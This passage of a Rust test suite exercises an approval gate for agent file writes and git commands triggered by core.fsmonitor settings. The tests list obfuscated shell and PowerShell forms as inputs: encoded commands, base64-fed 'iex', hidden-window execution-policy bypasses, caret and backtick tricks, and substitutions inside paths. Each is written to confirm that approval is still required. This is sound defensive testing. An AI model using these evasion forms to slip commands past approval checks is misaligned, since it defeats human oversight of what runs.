            "sh $(/bin/pwd)/tools/t.sh",
            "sh $(echo $PWD)/tools/t.sh",
            "sh \"$(cd tools && pwd -P)\"/t.sh",
            "sh $(pwd;)/tools/t.sh",
            "sh ${PWDX}/tools/t.sh",
            "sh $PWDX/tools/t.sh",
        ] {
            let config = in_git_config(value);
            for target in ["tools/t.sh", "docs/notes.md"] {
                assert_eq!(
                    judged_in(&config, &[], "write_file", target),
                    Decision::RequireApproval,
                    "{value} {target}"
                );
            }
        }
        assert!(
            judged_in(
                &in_git_config("sh a~+0/tools/t.sh"),
                &[],
                "write_file",
                "tools/t.sh"
            ) < Decision::RequireApproval
        );
        assert!(asks_everywhere("sh ~+x/tools/t.sh"));
        assert_eq!(
            without_working_folder(
                "~+0/a ${PWD%/}/b $(pwd)/c `pwd`/d $PWD''/e ${PWDX}/f $(ls)/g ${PWD}x \"$PWD\"/h"
            ),
            "a b c d e ${PWDX}/f $(ls)/g ${PWD}x h"
        );
    }

    #[test]
    fn agp_13_a_value_read_word_by_word_still_finds_the_known_ways_to_change_folder() {
        let padding = " a".repeat(MAX_SETTING_WORDS + 8);
        for changer in [
            "pwsh -Working tools -c x",
            "pwsh -wor tools -c x",
            "Set-Location tools; x",
            "PUSH-LOCATION tools; x",
            "SL tools; x",
            "cd/d tools & x",
            "make -C tools",
            "start /Dtools x",
        ] {
            let config = in_git_config(&format!("{changer}{padding}"));
            assert_eq!(
                judged_in(&config, &[], "write_file", "tools/new/x.sh"),
                Decision::RequireApproval,
                "{changer}"
            );
        }
        for plain in ["echo tools", "pwsh -w tools -c x", "Set-Locationx tools"] {
            let config = in_git_config(&format!("{plain}{padding}"));
            assert!(
                judged_in(&config, &[], "write_file", "tools/new/x.sh") < Decision::RequireApproval,
                "{plain}"
            );
        }
        assert!(may_change_folder("pwsh -wor x") && may_change_folder("SET-LOCATION x"));
        assert!(may_change_folder("x --ch y") && may_change_folder("sl x"));
        assert!(!may_change_folder("sh -c 'sh too''ls/t.sh'"));
    }

    #[test]
    fn agp_13_working_folder_spellings_are_read_in_one_pass() {
        assert_eq!(without_working_folder("$($(pwd)/a"), "$(a");
        assert_eq!(without_working_folder("``pwd`/a"), "`a");
        assert_eq!(without_working_folder("${PWD${PWD%/}/a ${PWD:-x}/b"), "a b");
        assert_eq!(without_working_folder("$(pwd)x $(pwd)"), "$(pwd)x $(pwd)");
        let spaced = format!("$({}pwd)/a", " ".repeat(MAX_WORKING_FOLDER_COMMAND));
        assert_eq!(without_working_folder(&spaced), spaced);
        let quoted = format!("$PWD{}/a", "'".repeat(MAX_QUOTES_AFTER_WORKING_FOLDER + 1));
        assert_eq!(without_working_folder(&quoted), quoted);
        for long in [
            "$(".repeat(200_000),
            "${PWD".repeat(80_000),
            "`".repeat(400_000),
            format!("{}$(pwd)/a", "$(".repeat(200_000)),
        ] {
            let stripped = without_working_folder(&long);
            assert!(stripped.len() + 7 >= long.len(), "{}", stripped.len());
        }
    }

    #[test]
    fn agp_13_options_after_dash_c_wrappers_and_cmd_switches_still_read_the_script() {
        for value in [
            "sh -c -x 'sh too\"\"ls/t.sh'",
            "sh -c -e 'sh too\"\"ls/t.sh'",
            "sh -c -o errexit 'sh too\"\"ls/t.sh'",
            "sh -c +o nounset -- 'sh too\"\"ls/t.sh'",
            "sh -c -x 'cd tools && ./t.sh'",
            "exec sh -xc 'sh too\"\"ls/t.sh'",
            "exec -a name sh -xc 'sh too\"\"ls/t.sh'",
            "nice -n 5 sh -xc 'sh too\"\"ls/t.sh'",
            "nohup sh -xc 'sh too\"\"ls/t.sh'",
            "timeout -s KILL 5 sh -xc 'sh too\"\"ls/t.sh'",
            "timeout -- 5 sh -xc 'sh too\"\"ls/t.sh'",
            "busybox sh -xc 'sh too\"\"ls/t.sh'",
            "nice env exec sh -xc 'sh too\"\"ls/t.sh'",
            "csh -fc 'sh too\"\"ls/t.sh'",
            "tcsh -fc 'sh too\"\"ls/t.sh'",
            "cmd /d/c \"sh too^ls/t.sh\"",
            "cmd /s /c \"sh too^ls/t.sh\"",
            "cmd /S /C \"sh too^ls/t.sh\"",
            "cmd /D/S/C \"sh too\"\"ls/t.sh\"",
            "cmd /c\"sh too\"\"ls/t.sh\"",
            "cmd /d/C\"sh too^ls/t.sh\"",
            "sh -c -O extglob 'sh too\"\"ls/t.sh'",
            "bash -c +O nullglob 'sh too\"\"ls/t.sh'",
            "bash -c -xo errexit 'sh too\"\"ls/t.sh'",
        ] {
            let config = in_git_config(value);
            assert_eq!(
                judged_in(&config, &[], "write_file", "tools/t.sh"),
                Decision::RequireApproval,
                "{value}"
            );
            assert!(
                judged_in(&config, &[], "write_file", "docs/notes.md") < Decision::RequireApproval,
                "{value}"
            );
        }
        for value in [
            "sh -x 'sh too\"\"ls/t.sh'",
            "nice node -xc 'sh too\"\"ls/t.sh'",
            "exec sh -c 'sh tools/other.sh'",
        ] {
            assert!(
                judged_in(&in_git_config(value), &[], "write_file", "tools/t.sh")
                    < Decision::RequireApproval,
                "{value}"
            );
        }
        assert_eq!(
            judged_in(
                &in_git_config("cmd /d 'sh too\"\"ls/t.sh'"),
                &[],
                "write_file",
                "tools/t.sh"
            ),
            Decision::RequireApproval
        );
        assert!(cmd_runs_script("/d/c") && cmd_runs_script("/C") && cmd_runs_script("/s/K"));
        assert_eq!(cmd_glued_script("/csh x"), Some("sh x"));
        assert_eq!(cmd_glued_script("/d/S/Kx"), Some("x"));
        assert_eq!(cmd_glued_script("/code"), Some("ode"));
        for token in ["/d/c", "/c", "/c/d", "c", "/s", "x/cy"] {
            assert_eq!(cmd_glued_script(token), None, "{token}");
        }
        assert_eq!(shell_option_values("-O") + shell_option_values("+o"), 2);
        assert_eq!(shell_option_values("-xo") + shell_option_values("-x"), 1);
        assert_eq!(shell_option_values("-ox") + shell_option_values("-oO"), 3);
        assert_eq!(shell_option_values("--echo") + shell_option_values("o"), 0);
        assert!(!cmd_runs_script("/code") && !cmd_runs_script("/d") && !cmd_runs_script("c"));
        assert_eq!(without_carets("a^b^^c^"), "ab^c");
        let tokens = |text: &str| value_tokens(text, true);
        assert_eq!(wrapper_next(&tokens("nice -n 5 sh")), Some(3));
        assert_eq!(wrapper_next(&tokens("timeout -k 1 5 sh")), Some(4));
        assert_eq!(wrapper_next(&tokens("timeout 5")), None);
        assert_eq!(wrapper_next(&tokens("exec")), None);
    }

    #[test]
    fn agp_13_more_ways_to_change_folder_make_the_folder_a_place() {
        for value in [
            "cmd /c \"cd/d tools && t.bat\"",
            "cmd /c \"cd /D tools && t.bat\"",
            "cmd /c \"cd too^ls && t.bat\"",
            "cmd /c cd too^ls",
            "cmd /c \"start /D tools t.bat\"",
            "cmd /c \"start /Dtools t.bat\"",
            "cmd /c \"start \"\" /d tools t.bat\"",
            "powershell -c \"Set-Location tools; ./t.ps1\"",
            "pwsh -c \"sl tools; ./t.ps1\"",
            "pwsh -c \"PUSH-LOCATION -Path tools; ./t.ps1\"",
            "pwsh -c \"chdir tools; ./t.ps1\"",
            "pwsh -c \"pushd tools; ./t.ps1\"",
            "pwsh -WorkingDirectory tools -c ./t.ps1",
            "pwsh -wd tools -File t.ps1",
            "powershell -workingdir tools -c ./t.ps1",
            "make -C tools",
            "make -Ctools",
            "gmake -sC tools",
            "make --directory=tools",
            "make --dir tools",
            "eval 'cd tools' && ./t.sh",
            "sh -c \"eval 'cd tools' && ./t.sh\"",
            "nice env -C tools ./t.sh",
            "exec make -C tools",
            "timeout 5 git -C tools status",
            "cmd /c c^d tools",
            "cmd /c c^d /D tools & t.bat",
            "cmd /c C^HDIR too^ls",
            "cmd /c s^tart /D tools t.bat",
        ] {
            let config = in_git_config(value);
            for target in ["tools/t.sh", "tools/new/x.sh"] {
                assert_eq!(
                    judged_in(&config, &[], "write_file", target),
                    Decision::RequireApproval,
                    "{value} {target}"
                );
            }
            assert!(
                judged_in(&config, &[], "write_file", "docs/notes.md") < Decision::RequireApproval,
                "{value}"
            );
        }
        for value in [
            "cmd /c \"start /min t.bat\"",
            "echo /Dtools",
            "pwsh -w tools -c x",
            "make -j tools",
            "eval true",
            "sh -c 'Set-Locationx tools'",
        ] {
            assert!(
                judged_in(&in_git_config(value), &[], "write_file", "tools/x.sh")
                    < Decision::RequireApproval,
                "{value}"
            );
        }
        let changes = |token: &str| changes_folder_with(token, &command_base(token));
        assert!(changes("cd/d") && changes("x;Set-Location") && changes("CHDIR/D"));
        assert!(!changes("cdx") && !changes("x/cd/d/e/f/g/h/i"));
    }

    #[test]
    fn agp_13_shell_short_options_with_c_and_dashes_after_c_read_the_script() {
        for value in [
            "sh -xc 'sh too\"\"ls/t.sh'",
            "bash -ec 'sh too\"\"ls/t.sh'",
            "/bin/dash -euc 'sh too\"\"ls/t.sh'",
            "sh -c -- 'sh too\"\"ls/t.sh'",
            "sh -o errexit -c 'sh too\"\"ls/t.sh'",
        ] {
            assert_eq!(
                judged_in(&in_git_config(value), &[], "write_file", "tools/t.sh"),
                Decision::RequireApproval,
                "{value}"
            );
        }
        for value in [
            "sh -x 'sh too\"\"ls/t.sh'",
            "node -xc 'sh too\"\"ls/t.sh'",
            "sh -c -- 'sh tools/other.sh'",
        ] {
            assert!(
                judged_in(&in_git_config(value), &[], "write_file", "tools/t.sh")
                    < Decision::RequireApproval,
                "{value}"
            );
        }
        assert!(short_options_with_c("-xc"));
        assert!(!short_options_with_c("-x"));
        assert!(!short_options_with_c("--c"));
        assert!(!short_options_with_c("-c1"));
    }

    #[test]
    fn agp_13_folders_a_setting_changes_into_are_places() {
        for value in [
            "env -C tools sh t.sh",
            "env -iC tools sh t.sh",
            "env --chdir=tools ./t.sh",
            "env --ch tools ./t.sh",
            "cd tools && sh t.sh",
            "cd -P tools; ./t.sh",
            "x;pushd tools; ./t.sh",
            "git -C tools -c alias.x=!./t.sh x",
            "git --exec-path=tools x",
            "git --git-dir tools x",
            "sh -c 'cd tools; sh t.sh'",
            "sh -c 'env --c=tools ./t.sh'",
            "sh -c 'x; git --exec-path=tools x'",
            "sh -c 'x; cd \"$PWD/tools\" && sh t.sh'",
        ] {
            let config = in_git_config(value);
            for target in ["tools/t.sh", "tools/new/x.sh"] {
                assert_eq!(
                    judged_in(&config, &[], "write_file", target),
                    Decision::RequireApproval,
                    "{value} {target}"
                );
            }
            assert!(
                judged_in(&config, &[], "write_file", "src/a.rs") < Decision::RequireApproval,
                "{value}"
            );
        }
        for value in [
            "env -u tools sh t.sh",
            "git -c core.x=tools x",
            "cd .. && sh t.sh",
            "git log -C tools",
        ] {
            assert!(
                judged_in(&in_git_config(value), &[], "write_file", "tools/x.sh")
                    < Decision::RequireApproval,
                "{value}"
            );
        }
    }

    fn locked_rules() -> UserRules {
        parse("DENY cmd:git push*", RuleSource::Locked, true).unwrap()
    }

    fn asks_under_lock(value: &str, target: &str) -> bool {
        let lock = locked_rules();
        judged_in(&in_git_config(value), &[&lock], "write_file", target)
            == Decision::RequireApproval
    }

    fn asks_everywhere(value: &str) -> bool {
        let config = in_git_config(value);
        judged_in(&config, &[], "write_file", "src/a.rs") == Decision::RequireApproval
    }

    #[test]
    fn agp_13_an_encoded_powershell_command_makes_the_whole_workspace_a_place() {
        for value in [
            "pwsh -enc YwBkACAAcwB1AGIA",
            "pwsh -e YwBkACAAcwB1AGIA",
            "pwsh -en YwBkACAAcwB1AGIA",
            "pwsh -ec YwBkACAAcwB1AGIA",
            "powershell -EncodedCommand YwBkACAAcwB1AGIA",
            "powershell -EncodedC YwBkACAAcwB1AGIA",
            "pwsh /enc YwBkACAAcwB1AGIA",
            "pwsh --encodedcommand YwBkACAAcwB1AGIA",
            "pwsh -enc:YwBkACAAcwB1AGIA",
            "pwsh -c ./t.ps1 -encodedarguments YwBk",
            "sh -c 'pwsh -enc YwBkACAAcwB1AGIA'",
            "start pwsh -ec YwBkACAAcwB1AGIA",
        ] {
            assert!(asks_everywhere(value), "{value}");
        }
        for value in ["pwsh -noprofile -ex bypass fsm", "sh -e fsm"] {
            assert!(!asks_everywhere(value), "{value}");
        }
    }

    #[test]
    fn agp_13_a_powershell_script_option_in_any_spelling_is_read() {
        for value in [
            "pwsh -co 'cd tools; ./t.ps1'",
            "pwsh -Comm 'cd tools; ./t.ps1'",
            "pwsh --command 'cd tools; ./t.ps1'",
            "pwsh /Command 'cd tools; ./t.ps1'",
            "pwsh -Command:'cd tools; ./t.ps1'",
            "pwsh -wd tools -fi t.ps1",
        ] {
            assert!(asks_under_lock(value, "tools/t.ps1"), "{value}");
            assert!(!asks_under_lock(value, "src/a.rs"), "{value}");
        }
        assert!(!asks_under_lock("pwsh -noprofile -c x", "tools/t.ps1"));
    }

    #[test]
    fn agp_13_unread_working_folder_forms_and_substitutions_in_paths_fail_closed() {
        for value in [
            "cd ${PWD:+tools}/ && ./t.sh",
            "cd $(echo tools) && ./t.sh",
            "cd `echo tools` && ./t.sh",
            "sh $((0))/tools/t.sh",
            "sh tools/$(echo t).sh",
            "bash -x $(echo tools/t.sh)",
            "`echo cd` tools; ./t.sh",
            "cd - && ./t.sh",
            "pushd +1 && ./t.sh",
        ] {
            assert!(asks_everywhere(value), "{value}");
        }
        for value in [
            "git log $(git merge-base a b)..HEAD",
            "echo $(date)",
            "cd tools && ./t.sh",
        ] {
            assert!(!asks_everywhere(value), "{value}");
        }
    }

    #[test]
    fn agp_13_a_script_fed_to_a_shell_through_its_input_is_read_or_fails_closed() {
        for value in [
            "echo 'cd tools && ./t.sh' | sh",
            "bash -s <<< 'cd tools && ./t.sh'",
            "printf 'cd tools\\n./t.sh' | bash",
            "echo 'cd tools; ./t.sh' | busybox sh",
        ] {
            assert!(asks_under_lock(value, "tools/new/x.sh"), "{value}");
            assert!(!asks_under_lock(value, "src/a.rs"), "{value}");
        }
        for value in [
            "cat tools/script.sh | sh",
            "sh < tools/script.sh",
            "printf '\\x63d tools\\n./t.sh' | bash",
            "git show HEAD:x | bash",
            "echo 'cd tools; ./t.ps1' | pwsh -Command -",
        ] {
            assert!(asks_everywhere(value), "{value}");
        }
        for value in ["ls | grep sh", "echo x | sort"] {
            assert!(!asks_everywhere(value), "{value}");
        }
    }

    #[test]
    fn agp_13_cmd_word_separators_and_glued_folder_changes_are_read() {
        for inner in [
            "cd /dtools & t.bat",
            "cd/dtools & t.bat",
            "cd.\\tools & t.bat",
            "cd %CD%\\tools & t.bat",
            "cd %cd%/tools & t.bat",
            "cd,tools & t.bat",
            "cd;tools & t.bat",
            "cd=tools & t.bat",
            "pushd,tools & t.bat",
            "@cd tools & t.bat",
            "@pushd tools & t.bat",
            "start/Dtools t.bat",
        ] {
            let value = format!("cmd /c \"{inner}\"");
            assert!(asks_under_lock(&value, "tools/t.bat"), "{value}");
            assert!(!asks_under_lock(&value, "src/a.rs"), "{value}");
        }
        assert!(asks_everywhere(
            "cmd /c \"set d=tools& call cd %d% & t.bat\""
        ));
        assert!(!asks_under_lock(
            "cmd /c \"echo,tools & t.bat\"",
            "tools/t.bat"
        ));
    }

    #[test]
    fn agp_13_every_file_sharing_a_bare_word_stem_is_a_place() {
        let lock = locked_rules();
        for (files, value) in [
            (&["foo.a", "foo.bat"][..], "cmd /c foo"),
            (&["foo.a/x", "foo.bat"][..], "sh foo"),
            (&["foo.0", "foo.x.y", "foo.cmd"][..], "cmd /c foo"),
        ] {
            let (_dir, ws, root) = repo(&in_git_config(value));
            for file in files {
                let path = root.join(file);
                std::fs::create_dir_all(path.parent().unwrap()).unwrap();
                std::fs::write(&path, "x").unwrap();
            }
            let write =
                |path: &str| evaluate_on_disk(rules(), &ws, &[&lock], "write_file", path).decision;
            let runnable = files.last().unwrap();
            assert_eq!(
                write(runnable),
                Decision::RequireApproval,
                "{value} {runnable}"
            );
            assert!(write("src/a.rs") < Decision::RequireApproval, "{value}");
        }
        let (_dir, ws, root) = repo(&in_git_config("cmd /c foo"));
        for n in 0..=MAX_SAME_STEM {
            std::fs::write(root.join(format!("foo.{n}")), "").unwrap();
        }
        assert_eq!(
            evaluate_on_disk(rules(), &ws, &[&lock], "write_file", "src/a.rs").decision,
            Decision::RequireApproval
        );
        let (_dir, ws, root) = repo(&in_git_config("cmd /c bar"));
        std::fs::write(root.join("foo.a"), "").unwrap();
        std::fs::write(root.join("foo.bat"), "").unwrap();
        assert!(
            evaluate_on_disk(rules(), &ws, &[&lock], "write_file", "foo.bat").decision
                < Decision::RequireApproval
        );
    }

    #[test]
    fn agp_13_a_shell_after_any_wrapper_reads_its_dash_c_script() {
        for wrapper in [
            "command",
            "time",
            "stdbuf -oL",
            "xargs",
            "setsid",
            "winpty",
            "start",
            "mywrap --flag",
        ] {
            let value = format!("{wrapper} bash -xc 'cd tools; ./t.sh'");
            assert!(asks_under_lock(&value, "tools/new/x.sh"), "{value}");
            assert!(!asks_under_lock(&value, "src/a.rs"), "{value}");
        }
        assert!(!asks_under_lock("mywrap --flag bash x", "tools/new/x.sh"));
    }

    #[test]
    fn agp_13_long_programs_working_directory_and_option_values_are_read() {
        let long_cd = format!("/{}bin/cd tools && ./t.sh", "usr/".repeat(20));
        let long_pushd = format!("/{}pushd tools && ./t.sh", "aa/".repeat(30));
        for value in [
            long_cd.as_str(),
            long_pushd.as_str(),
            "pwsh -wo tools -c ./t.ps1",
            "pwsh /wd tools /c ./t.ps1",
            "pwsh /WorkingDirectory tools -c ./t.ps1",
            "pwsh -wd:tools -c ./t.ps1",
            "pwsh /wd:tools -c ./t.ps1",
            "sh -c -ox errexit 'cd tools; ./t.sh'",
            "bash -c -oe errexit 'cd tools; ./t.sh'",
            "bash -c +ox errexit 'cd tools; ./t.sh'",
            "bash -c -oo errexit nounset 'cd tools; ./t.sh'",
        ] {
            assert!(asks_under_lock(value, "tools/new/x.sh"), "{value}");
            assert!(!asks_under_lock(value, "src/a.rs"), "{value}");
        }
        let long_file = format!("/{}bin/c{} tools", "usr/".repeat(20), "d".repeat(70));
        assert!(!asks_under_lock(&long_file, "tools/new/x.sh"));
    }

    #[test]
    fn agp_13_powershell_folder_forms_are_read_or_fail_closed() {
        for value in [
            "pwsh -c 'Set-Location -Path:tools; ./t.ps1'",
            "pwsh -c 'sl -LiteralPath:tools; ./t.ps1'",
            "pwsh -c 'Set-Location $pwd/tools; ./t.ps1'",
            "pwsh -c 'Push-Location -StackName s tools; ./t.ps1'",
            "pwsh -c 'c`d tools; ./t.ps1'",
            "pwsh -c 'Set-Lo`cation tools; ./t.ps1'",
        ] {
            assert!(asks_under_lock(value, "tools/new/x.sh"), "{value}");
            assert!(!asks_under_lock(value, "src/a.rs"), "{value}");
        }
        for value in [
            "pwsh -c 'Set-Location (Join-Path $PWD tools); ./t.ps1'",
            "pwsh -c 'Set-Location ($x); ./t.ps1'",
        ] {
            assert!(asks_under_lock(value, "src/a.rs"), "{value}");
        }
    }

    #[test]
    fn agp_13_more_folder_options_and_program_names_from_variables() {
        for value in [
            "fish -c 'cd tools; ./t.sh'",
            "fish --command='cd tools; ./t.sh'",
            "fish --command 'cd tools; ./t.sh'",
            "make --di=tools",
            "make --dir tools",
            "ninja -C tools",
            "npm --prefix tools run x",
            "npm -C tools run x",
            "pnpm -C tools run x",
            "pnpm --dir tools run x",
            "yarn --cwd tools run x",
            "go -C tools run .",
            "tar -C tools -xf x.tar",
            "tar --directory=tools -xf x.tar",
            "cmake --build tools",
            "cmake -S tools -B b",
            "cmake -B tools",
            "just -d tools x",
            "just --working-directory tools x",
        ] {
            assert!(asks_under_lock(value, "tools/new/x.sh"), "{value}");
            assert!(!asks_under_lock(value, "src/a.rs"), "{value}");
        }
        for value in [
            "c=cd; $c tools; ./t.sh",
            "${x:-cd} tools; ./t.sh",
            "$'cd' tools && ./t.sh",
            "$\"cd\" tools && ./t.sh",
        ] {
            assert!(asks_everywhere(value), "{value}");
        }
        assert!(!asks_under_lock("make -s fsm", "tools/new/x.sh"));
    }

    #[test]
    fn agp_13_a_value_changing_into_too_many_folders_makes_the_whole_workspace_a_place() {
        let many: Vec<String> = (0..=MAX_SETTING_PLACES)
            .map(|n| format!("cd {n}"))
            .collect();
        let many = many.join(";");
        assert!(many.len() < MAX_SETTING_BYTES);
        assert!(asks_everywhere(&many));
        let repeated = vec!["cd t"; MAX_SETTING_PLACES + 8].join(";");
        assert!(repeated.len() < MAX_SETTING_BYTES);
        assert!(!asks_everywhere(&repeated));
        assert!(asks_under_lock(&repeated, "t/new/x.sh"));
        assert!(!asks_everywhere("cd f0; cd f1; ./t.sh"));
    }

    #[test]
    fn agp_13_a_command_naming_more_paths_than_the_lookup_budget_asks() {
        let deep = |count: usize| {
            (0..count)
                .map(|n| format!("d{n}/{}f", "x/".repeat(100)))
                .collect::<Vec<_>>()
                .join(" ")
        };
        let (_dir, ws, _root) = repo(&in_git_config("sh tools/t.sh"));
        let started = std::time::Instant::now();
        let many = format!("cat {}", deep(MAX_DISK_LOOKUPS / 100 + 50));
        assert_eq!(
            evaluate_on_disk(rules(), &ws, &[], &many, ".").decision,
            Decision::RequireApproval
        );
        let few = format!("cat {}", deep(10));
        assert!(
            evaluate_on_disk(rules(), &ws, &[], &few, ".").decision < Decision::RequireApproval
        );
        assert!(started.elapsed() < std::time::Duration::from_secs(3));
    }

    #[test]
    fn agp_13_a_variable_in_a_launcher_path_or_folder_makes_the_whole_workspace_a_place() {
        let lock = locked_rules();
        for value in [
            "sh $x/t.sh",
            "sh ${x}/t.sh",
            "sh $OLDPWD/t.sh",
            "sh \"$OLDPWD\"/t.sh",
            "sh ${OLDPWD}/t.sh",
            "cd $x && sh t.sh",
            "cmd /c %x%\\t.bat",
            "cmd /v /c !x!\\t.bat",
            "cmd /v:on /c \"cd !x! & t.bat\"",
            "pwsh -c \"& $env:x/t.ps1\"",
            "sh ~-/t.sh",
            "cd ~- && sh t.sh",
            "sh $CDPATH/t.sh",
            "CDPATH=tools; cd t && sh t.sh",
            "sh $x",
            "sh \"$x\"",
            "./$x/t.sh",
            ". $x/t.sh",
            "python $x/t.py",
            "sh ${HOME:-tools}/t.sh",
            "sh $HOME$x/t.sh",
            "sh ~/$x/t.sh",
            "bash -c \"sh $x/t.sh\"",
            "bash -c 'sh $0/t.sh' tools",
            "git -c core.fsmonitor='sh $x/t.sh' status",
        ] {
            assert!(asks_everywhere(value), "{value}");
            assert!(asks_under_lock(value, "src/a.rs"), "{value}");
            assert_eq!(
                judged_in(&in_git_config(value), &[&lock], "git status", "."),
                Decision::RequireApproval,
                "{value}"
            );
        }
        let (_dir, ws, _root) = repo(&in_git_config("sh tools/t.sh"));
        for action in [
            "git -c core.fsmonitor='sh $x/t.sh' status",
            "git -c \"core.fsmonitor=sh $OLDPWD/t.sh\" status",
            "git -c core.fsmonitor='cd $x && sh t.sh' status",
        ] {
            assert_eq!(
                evaluate_on_disk(rules(), &ws, &[&lock], action, ".").decision,
                Decision::RequireApproval,
                "{action}"
            );
        }
        for value in [
            "sh $HOME/t.sh",
            "sh ${HOME}/t.sh",
            "sh \"$HOME\"/t.sh",
            "sh ~/t.sh",
            "sh $GIT_DIR/hooks/x",
            "sh '$x/t.sh'",
            "git log $x",
            "sh $PWD/tools/t.sh",
            "cd ~ && sh t.sh",
        ] {
            assert!(!asks_everywhere(value), "{value}");
        }
    }

    #[test]
    fn agp_13_home_variables_name_the_profile_folder_like_tilde() {
        let top = Path::new("C:\\w");
        let profile_file = setting_place(top, "~/t.sh");
        for value in [
            "sh $HOME/t.sh",
            "sh ${HOME}/t.sh",
            "sh \"$HOME\"/t.sh",
            "sh ~/t.sh",
            "bash -c 'sh $HOME/t.sh'",
        ] {
            let code = read_fsmonitor(value);
            assert!(
                code.places.iter().any(|(place, _)| *place == profile_file),
                "{value}"
            );
        }
        let code = read_fsmonitor("pwsh -c \"& $env:USERPROFILE/t.sh\"");
        assert!(code.places.iter().any(|(place, _)| *place == profile_file));
        let code = read_fsmonitor("cmd /c %USERPROFILE%\\t.bat");
        let profile_bat = setting_place(top, "~\\t.bat");
        assert!(code.places.iter().any(|(place, _)| *place == profile_bat));
        assert_eq!(home_spelling("$HOME/t.sh").as_deref(), Some("~/t.sh"));
        assert_eq!(
            home_spelling("$env:home\\t.ps1").as_deref(),
            Some("~\\t.ps1")
        );
        assert_eq!(home_spelling("$GIT_DIR/x"), None);
        assert_eq!(home_spelling("$HOMEx/t.sh"), None);
        for word in [
            "${HOME:-x}",
            "$HOMEx",
            "$1",
            "!x!",
            "~-",
            "~-/x",
            "%x%\\t",
            "$'x'",
        ] {
            assert!(has_unknown_variable(word), "{word}");
        }
        for word in [
            "$HOME",
            "~/x",
            "%UserProfile%\\x",
            "--f=$HOME/x",
            "a!b",
            "50%",
        ] {
            assert!(!has_unknown_variable(word), "{word}");
        }
    }

    fn asks_with_no_rules(value: &str, target: &str) -> bool {
        judged_in(&in_git_config(value), &[], "write_file", target) == Decision::RequireApproval
    }

    #[test]
    fn agp_13_powershell_dashes_command_with_args_and_unknown_options_are_read_or_fail_closed() {
        for option in [
            "\u{2013}c",
            "\u{2014}c",
            "\u{2015}c",
            "\u{2212}c",
            "-cwa",
            "-CommandWithArgs",
            "--CommandWithArgs",
            "/cwa",
            "\u{2013}Command",
        ] {
            let value = format!("pwsh -NoProfile {option} 'cd tools; ./t.ps1'");
            assert!(asks_with_no_rules(&value, "tools/t.ps1"), "{value}");
            assert!(!asks_everywhere(&value), "{value}");
        }
        for value in [
            "pwsh \u{2013}enc YwBkACAAdABvAG8AbABzAA==",
            "pwsh \u{2014}e YwBkACAAdABvAG8AbABzAA==",
            "pwsh -NoProfile -Version 7 -c x",
            "pwsh -SettingsFile s.json -c x",
            "pwsh -Login -c x",
            "pwsh -NoProfile -c \"iex ([Text.Encoding]::Unicode.GetString([Convert]::FromBase64String('YwBk')))\"",
            "pwsh -c \"& ([scriptblock]::Create('cd tools; ./t.ps1'))\"",
            "pwsh -c 'Get-Content tools/t.ps1 | iex'",
            "pwsh -c 'Invoke-Expression x'",
            "pwsh-preview -c x",
            "powershell7x -c x",
            "POWERS~1.EXE -c x",
            "C:/Windows/System32/WINDOW~1/v1.0/POWERS~1.EXE -NoProfile -c x",
            "timeout 5 POWERS~1.EXE -c x",
        ] {
            assert!(asks_everywhere(value), "{value}");
        }
        for value in [
            "pwsh -NoProfile -NoLogo -NonInteractive -ExecutionPolicy Bypass -WindowStyle Hidden -c x",
            "pwsh -nop -w hidden -noni -ex bypass -File fsm.ps1",
            "pwsh -InputFormat text -OutputFormat text -Sta -ConfigurationName c -c x",
            "pwsh -ExecutionPolicy:Bypass -Mta -NoExit -c x",
            "powershell.exe -NoProfile -Command x",
            "pwsh7 -c x",
            "git log HEAD~1",
        ] {
            assert!(!asks_everywhere(value), "{value}");
        }
        assert!(unread_program_name(
            "POWERS~1.EXE",
            &base_program("POWERS~1.EXE")
        ));
        assert!(unread_program_name("PROGRA~2/x.exe", "x"));
        assert!(!unread_program_name("pwsh.exe", &base_program("pwsh.exe")));
    }

    #[test]
    fn agp_13_a_substitution_inside_a_program_or_path_word_fails_closed() {
        for value in [
            "./tools/t$(echo).sh",
            "./too$()ls/t.sh",
            "./tools/t``.sh",
            "tools/t$(:).sh",
            "./t$(echo).sh",
            "./tools/t$((0))x.sh",
            "./tools/t\"$(echo)\".sh",
            "exec ./tools/t$(echo).sh",
            "command ./tools/t$(echo).sh",
            "timeout 5 tools/t$(echo).sh",
            "nice -n 1 ./tools/t$(echo).sh",
            "stdbuf -oL ./tools/t$(echo).sh",
            "nice -n $(echo 1) sh t.sh",
            "sh t$(echo).sh",
            "sh <(echo cd tools)",
            "diff <(cat a) b",
        ] {
            assert!(asks_everywhere(value), "{value}");
        }
        for value in [
            "git log $(git merge-base a b)..HEAD",
            "git commit -m \"$(cat .git/MSG)\"",
            "echo $(date)",
            "x=$(date) git status",
            "sh -c 'echo $(date) > out.txt'",
        ] {
            assert!(!asks_everywhere(value), "{value}");
        }
        assert!(path_with_substitution("./a$(b)c/d"));
        assert!(path_with_substitution("t`x`.sh"));
        assert!(!path_with_substitution("c`d"));
        assert!(!path_with_substitution("$(a/b)"));
    }

    #[test]
    fn agp_13_powershell_code_built_or_found_while_it_runs_fails_closed() {
        for value in [
            "pwsh -c \"iex('cd tools; ./t.ps1')\"",
            "pwsh -c \"$ExecutionContext.InvokeCommand.InvokeScript('cd tools')\"",
            "pwsh -c \"& $ExecutionContext.InvokeCommand.NewScriptBlock('cd tools')\"",
            "pwsh -c \"Start-Process pwsh -ArgumentList '-EncodedCommand','YwBk'\"",
            "pwsh -c \"& (gcm i?x) x\"",
            "pwsh -c \"&(gcm *ke-ex*) x\"",
            "pwsh -c \". (Join-Path tools t.ps1)\"",
            "pwsh -c \"(gcm i?x).Invoke('x')\"",
            "pwsh -c \"Set-Alias z Invoke-Expression; z x\"",
        ] {
            assert!(asks_everywhere(value), "{value}");
        }
        for value in [
            "pwsh -c \"& ./t.ps1 && (git status)\"",
            "pwsh -c \"& git status\"",
            "cmd /c \"cd tools&(t.bat)\"",
        ] {
            assert!(!asks_everywhere(value), "{value}");
        }
        assert!(calls_a_computed_command("& (x)"));
        assert!(calls_a_computed_command("a; .(x)"));
        assert!(!calls_a_computed_command("a && (b)"));
        assert!(!calls_a_computed_command("a.(b)"));
    }

    #[test]
    fn agp_13_cmd_folder_changes_glued_to_a_separator_are_read_in_every_mode() {
        for inner in [
            "cd.\\tools&t.bat",
            "chdir.\\tools&t.bat",
            "pushd.\\tools&t.bat",
            "cd./tools&t.bat",
            "cd\\tools&t.bat",
            "cd tools&t.bat",
            "cd.\\tools|t.bat",
        ] {
            for value in [
                format!("cmd //d //c \"{inner}\""),
                format!("cmd /c \"{inner}\""),
            ] {
                assert!(asks_with_no_rules(&value, "tools/t.bat"), "{value}");
                assert!(!asks_with_no_rules(&value, "src/a.rs"), "{value}");
            }
        }
